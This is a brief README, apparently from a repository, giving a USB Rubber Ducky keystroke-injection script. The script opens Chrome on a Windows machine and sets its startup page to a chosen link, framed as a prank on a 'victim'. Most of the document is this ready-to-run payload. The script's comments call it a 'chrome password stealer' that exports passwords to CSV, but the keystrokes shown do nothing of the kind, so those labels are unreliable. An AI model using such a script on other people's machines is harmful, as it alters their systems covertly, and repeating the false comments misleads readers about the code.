### /!\ Only works on Google Chrome
For leagal reasons, please make sure you have someone's permission before accessing their machine.
This is intended to be used as a joke. With their permission, you could change the victim's default webpage to something funny (i.e. [this](https://www.youtube.com/watch?v=dQw4w9WgXcQ)).
### Use:
You will first have to edit the text file and replace the default link with the one you want the victim to land on.
Once this is done, you can save it and use it correctly.

Ducky code:
<pre><code>
REM Author: Guereak
REM Ducky chrome password stealer for Windows 10/11
REM Only works if the user has chrome
Delay 1000
REM ----------- opens chrome web browser
GUI r
DELAY 500
STRING chrome
DELAY 400
ENTER
DELAY 600
REM ----------- exports passwords into csv file
STRING chrome://settings/onStartup
ENTER
DELAY 1000
TAB
DELAY 100
TAB
DELAY 100
DOWN
DELAY 100
DOWN
DELAY 100
TAB
DELAY 100
ENTER
DELAY 100
REM -----REPLACE THIS WITH THE LINK YOU WANT TO SET AS DEFAULT STARTUP PAGE
STRING github.com/Guereak
REM -----------------------
DELAY 200
ALT f4
</code></pre>